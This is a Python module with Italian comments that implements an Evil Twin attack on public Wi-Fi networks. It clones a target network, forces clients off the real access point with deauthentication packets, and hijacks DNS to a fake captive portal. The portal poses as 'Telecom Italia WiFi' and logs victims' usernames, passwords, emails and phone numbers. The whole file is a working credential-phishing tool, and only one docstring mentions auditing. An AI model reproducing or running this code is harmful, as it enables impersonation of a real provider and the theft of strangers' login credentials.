"""
Evil Twin attack con captive portal per reti pubbliche.
Cattura credenziali inserite dagli utenti nel portal.
"""

import subprocess
import threading
import os
import time
import signal
import tempfile


class EvilTwin:
    """
    Crea un Evil Twin (AP gemello) con captive portal.
    Utile per audit di sicurezza di reti pubbliche.
    """

    def __init__(self, interface):
        self.interface = interface
        self.processes = {}
        self.running = False
        self.temp_dir = tempfile.mkdtemp(prefix='evil_twin_')
        self.callback = None
        self.credentials = []
        
        # Path configurazioni
        self.hostapd_conf = os.path.join(self.temp_dir, 'hostapd.conf')
        self.dnsmasq_conf = os.path.join(self.temp_dir, 'dnsmasq.conf')
        self.php_portal = os.path.join(self.temp_dir, 'portal.php')
        self.creds_file = os.path.join(self.temp_dir, 'credentials.txt')

    def start_attack(self, target_essid, target_bssid, target_channel,
                     interface_ip='10.0.0.1', callback=None):
        """
        Avvia Evil Twin attack.
        
        Args:
            target_essid: NOME DELLA RETE da clonare
            target_bssid: BSSID (opzionale)
            target_channel: Canale
            interface_ip: IP dell'interfaccia fake AP
            callback: Callback stato
        """
        self.callback = callback
        self.running = True
        
        # 1. Configura hostapd
        self._setup_hostapd(target_essid, target_channel)
        
        # 2. Configura dnsmasq (DHCP + DNS)
        self._setup_dnsmasq(interface_ip)
        
        # 3. Crea captive portal
        self._setup_captive_portal(interface_ip)
        
        # 4. Imposta IP sull'interfaccia
        subprocess.run(
            ['ip', 'addr', 'add', f'{interface_ip}/24', 'dev', self.interface],
            capture_output=True, timeout=5
        )
        subprocess.run(
            ['ip', 'link', 'set', self.interface, 'up'],
            capture_output=True, timeout=5
        )
        
        # 5. Avvia deauth sul canale originale per forzare connessione
        deauth_cmd = [
            'aireplay-ng',
            '--deauth', '5',
            '-a', target_bssid,
            self.interface
        ]
        subprocess.Popen(deauth_cmd, stdout=subprocess.DEVNULL, 
                         stderr=subprocess.DEVNULL)
        
        # 6. Avvia dnsmasq
        self.processes['dnsmasq'] = subprocess.Popen(
            ['dnsmasq', '-C', self.dnsmasq_conf, '--no-daemon'],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL
        )
        
        time.sleep(1)
        
        # 7. Avvia hostapd
        self.processes['hostapd'] = subprocess.Popen(
            ['hostapd', self.hostapd_conf],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL
        )
        
        if self.callback:
            self.callback(f"Evil Twin '{target_essid}' avviato su {self.interface}")
            self.callback(f"Captive portal: http://{interface_ip}")
        
        # Thread per monitoraggio credenziali
        thread = threading.Thread(target=self._monitor_creds, daemon=True)
        thread.start()
        
        return self.temp_dir

    def _setup_hostapd(self, essid, channel):
        """Crea configurazione hostapd."""
        config = f"""interface={self.interface}
driver=nl80211
ssid={essid}
hw_mode=g
channel={channel}
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
wpa=2
wpa_passphrase=pleaseupdate
wpa_key_mgmt=WPA-PSK
wpa_pairwise=TKIP
rsn_pairwise=CCMP
"""
        with open(self.hostapd_conf, 'w') as f:
            f.write(config)

    def _setup_dnsmasq(self, interface_ip):
        """Crea configurazione dnsmasq."""
        config = f"""interface={self.interface}
dhcp-range={interface_ip.rsplit('.', 1)[0]}.10,{interface_ip.rsplit('.', 1)[0]}.100,255.255.255.0,12h
dhcp-option=3,{interface_ip}
dhcp-option=6,{interface_ip}
server=8.8.8.8
log-queries
log-dhcp
listen-address={interface_ip}
address=/#/{interface_ip}
"""
        with open(self.dnsmasq_conf, 'w') as f:
            f.write(config)

    def _setup_captive_portal(self, interface_ip):
        """Crea la pagina del captive portal (PHP semplice)."""
        portal_html = f"""<?php
// Captive Portal - WiFi Auditor
$creds_file = "{{$this->creds_file}}";
$timestamp = date('Y-m-d H:i:s');
$ip = $_SERVER['REMOTE_ADDR'];
$user_agent = $_SERVER['HTTP_USER_AGENT'];

// Raccolta credenziali
$username = isset($_POST['username']) ? $_POST['username'] : '';
$password = isset($_POST['password']) ? $_POST['password'] : '';
$email = isset($_POST['email']) ? $_POST['email'] : '';
$phone = isset($_POST['phone']) ? $_POST['phone'] : '';

if ($username && $password) {{
    $entry = "[{{$timestamp}}] IP: {{$ip}} | User: {{$username}} | Pass: {{$password}}";
    if ($email) $entry .= " | Email: {{$email}}";
    if ($phone) $entry .= " | Phone: {{$phone}}";
    $entry .= " | UA: {{$user_agent}}\\n";
    file_put_contents($creds_file, $entry, FILE_APPEND);
    
    // Reindirizza
    header('Location: https://www.google.com');
    exit;
}}
?>
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>WiFi - Accesso Richiesto</title>
    <style>
        * {{ margin:0; padding:0; box-sizing:border-box; }}
        body {{ 
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            min-height: 100vh;
            display: flex;
            align-items: center;
            justify-content: center;
        }}
        .container {{
            background: white;
            border-radius: 16px;
            padding: 40px;
            width: 400px;
            max-width: 90vw;
            box-shadow: 0 20px 60px rgba(0,0,0,0.3);
        }}
        .logo {{
            text-align: center;
            margin-bottom: 30px;
        }}
        .logo h1 {{ color: #333; font-size: 24px; }}
        .logo p {{ color: #888; font-size: 14px; margin-top: 5px; }}
        .form-group {{ margin-bottom: 20px; }}
        label {{ display: block; margin-bottom: 5px; color: #555; font-size: 14px; }}
        input[type="text"],
        input[type="password"],
        input[type="email"] {{
            width: 100%;
            padding: 12px 16px;
            border: 2px solid #e1e1e1;
            border-radius: 8px;
            font-size: 16px;
            transition: border-color 0.3s;
        }}
        input:focus {{ border-color: #667eea; outline: none; }}
        button {{
            width: 100%;
            padding: 14px;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            color: white;
            border: none;
            border-radius: 8px;
            font-size: 16px;
            font-weight: 600;
            cursor: pointer;
            transition: transform 0.2s;
        }}
        button:hover {{ transform: translateY(-2px); }}
        .terms {{ text-align: center; margin-top: 20px; font-size: 12px; color: #999; }}
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">
            <h1>🔒 Accesso alla Rete WiFi</h1>
            <p>Inserisci le tue credenziali per accedere a Internet</p>
        </div>
        <form method="POST">
            <div class="form-group">
                <label>Nome Utente / Email</label>
                <input type="text" name="username" placeholder="Il tuo nome utente" required>
            </div>
            <div class="form-group">
                <label>Password</label>
                <input type="password" name="password" placeholder="La tua password" required>
            </div>
            <button type="submit">Connetti</button>
        </form>
        <div class="terms">
            Accettando termini e condizioni della rete pubblica<br>
            Powered by Telecom Italia WiFi
        </div>
    </div>
</body>
</html>
"""
        # Salva portal
        with open(self.php_portal, 'w') as f:
            f.write(portal_html)

    def _monitor_creds(self):
        """Monitora il file delle credenziali."""
        last_size = 0
        while self.running:
            if os.path.exists(self.creds_file):
                current_size = os.path.getsize(self.creds_file)
                if current_size > last_size:
                    with open(self.creds_file, 'r') as f:
                        f.seek(last_size)
                        new_lines = f.readlines()
                        for line in new_lines:
                            line = line.strip()
                            if line:
                                self.credentials.append(line)
                                if self.callback:
                                    self.callback(f"[CAPTURED] {line}")
                    last_size = current_size
            time.sleep(1)

    def get_credentials(self):
        """Restituisce le credenziali catturate."""
        return self.credentials

    def stop_attack(self):
        """Ferma l'attacco Evil Twin."""
        self.running = False
        
        for name, proc in self.processes.items():
            if proc:
                proc.terminate()
                try:
                    proc.wait(timeout=5)
                except:
                    proc.kill()
        
        # Ripristina NetworkManager
        subprocess.run(['systemctl', 'restart', 'NetworkManager'],
                       capture_output=True, timeout=10)
        
        if self.callback:
            self.callback("Evil Twin fermato.")
